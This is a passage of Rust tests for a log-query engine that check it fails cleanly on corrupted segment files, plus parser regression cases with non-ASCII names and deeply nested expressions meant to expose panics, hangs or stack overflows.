            println!("RUN corrupt offset={at} ({frac}) mode={mode}");
            let _ = std::io::stdout().flush();
            let reader = match run_guarded(
                {
                    let p = p.clone();
                    move || SegmentReader::open_local(&p).map(Arc::new).map_err(|e| short(&format!("{e:#}"), 200))
                },
                per_query_timeout(),
            ) {
                Guarded::Done(Ok(r)) => r,
                Guarded::Done(Err(e)) => {
                    println!("  open failed closed: {e}");
                    n_err += 1;
                    continue;
                }
                Guarded::Panic(m) => {
                    println!("  open PANIC: {m}");
                    bad.push(format!("offset {at} {mode}: open panicked: {m}"));
                    continue;
                }
                Guarded::Hang => {
                    bad.push(format!("offset {at} {mode}: open hung"));
                    continue;
                }
            };
            let segs = Arc::new(vec![reader]);
            for q in queries {
                for forced2 in [false, true] {
                    let name = if forced2 { "g2" } else { "auto" };
                    let eng = new_engine();
                    match exec_gear(&eng, &segs, q, forced2, &scope) {
                        Guarded::Done(Ok(raw)) => {
                            let mut rows: Vec<String> = raw.rows.iter().map(loose_row).collect();
                            rows.sort();
                            let got = rows.join("\n");
                            let want = baseline.get(&(q.to_string(), forced2)).cloned().unwrap_or_default();
                            if got == want {
                                n_same += 1;
                            } else {
                                println!(
                                    "  WRONG ANSWER, NO ERROR [{name}] {q} (truncated={}):\n    got : {}\n    want: {}",
                                    raw.truncated,
                                    short(&got, 300),
                                    short(&want, 300)
                                );
                                bad.push(format!("offset {at} {mode} [{name}] {q}: wrong answer without error"));
                            }
                        }
                        Guarded::Done(Err(e)) => {
                            n_err += 1;
                            println!("  failed closed [{name}] {q}: {}", short(&e, 140));
                        }
                        Guarded::Panic(m) => {
                            println!("  PANIC [{name}] {q}: {m}");
                            bad.push(format!("offset {at} {mode} [{name}] {q}: panic {}", short(&m, 120)));
                        }
                        Guarded::Hang => {
                            bad.push(format!("offset {at} {mode} [{name}] {q}: hang"));
                        }
                    }
                }
            }
        }
    }
    println!("R2C corrupt summary: failed-closed={n_err} identical-answer={n_same} bad={}", bad.len());
    assert!(bad.is_empty(), "corrupt segment produced wrong answers or crashes: {bad:#?}");
}

// ------------------------------------------------------------------------------------------
// R1 A3.3: the named panicking inputs. Run alone (a stack overflow aborts the process).
// ------------------------------------------------------------------------------------------

#[test]
fn r2_c_a33_parser_regressions() {
    spawn_global_watchdog(5 * 60);
    let depth: usize = std::env::var("R2_C_DEPTH").ok().and_then(|x| x.parse().ok()).unwrap_or(20_000);
    let inputs: Vec<(String, String)> = vec![
        ("as-nonascii".into(), "* | stats count as número".into()),
        ("by-nonascii".into(), "* | stats count by número".into()),
        ("as-nonascii-by".into(), "* | stats count as ñ by é".into()),
        ("agg-reversed-parens".into(), "* | stats )(".into()),
        ("agg-nonascii-func".into(), "* | stats sum(日本語) as 合計 by ユーザー".into()),
        ("timechart-nonascii".into(), "* | timechart span=1h count as número by ñ".into()),
        ("eval-nonascii".into(), "* | eval ñ=\"é\" | where ñ=\"é\"".into()),
        ("lone-amp".into(), "* | eval x=1 & 2".into()),
        ("lone-pipe-in-eval".into(), "* | eval x=(1 | 2)".into()),
        ("paren-filter".into(), format!("{}a=1{}", "(".repeat(depth), ")".repeat(depth))),
        ("not-chain".into(), format!("{}a=1", "NOT ".repeat(depth))),
        ("eval-paren".into(), format!("* | eval x={}1{}", "(".repeat(depth), ")".repeat(depth))),
        ("eval-neg".into(), format!("* | eval x={}1", "-".repeat(depth))),
        ("where-paren".into(), format!("* | where {}a=1{}", "(".repeat(depth), ")".repeat(depth))),
    ];
    let mut bad = Vec::new();
    for (name, q) in inputs {
        println!("RUN a33 {name} len={} head={}", q.len(), short(&q, 60));
        let _ = std::io::stdout().flush();
        let (tx, rx) = mpsc::channel();
        let q2 = q.clone();
        // 2 MiB stack: same as a tokio worker thread.
        std::thread::Builder::new()
            .stack_size(2 << 20)
            .spawn(move || {
                let r = std::panic::catch_unwind(|| {
                    parse_and_optimize(&q2).map(|_| ()).map_err(|e| short(&format!("{e:#}"), 120))
                });
                let _ = tx.send(r.map_err(panic_msg));
            })
            .unwrap();
        match rx.recv_timeout(Duration::from_secs(20)) {
            Ok(Ok(r)) => println!("  -> returned {r:?}"),
            Ok(Err(m)) => {
                println!("  -> PANIC {m}");
                bad.push(format!("{name}: panic {}", short(&m, 120)));
            }
            Err(_) => {
                println!("  -> HANG");
                bad.push(format!("{name}: hang"));
            }
        }
    }
    assert!(bad.is_empty(), "A3.3 inputs still panic or hang: {bad:#?}");
}
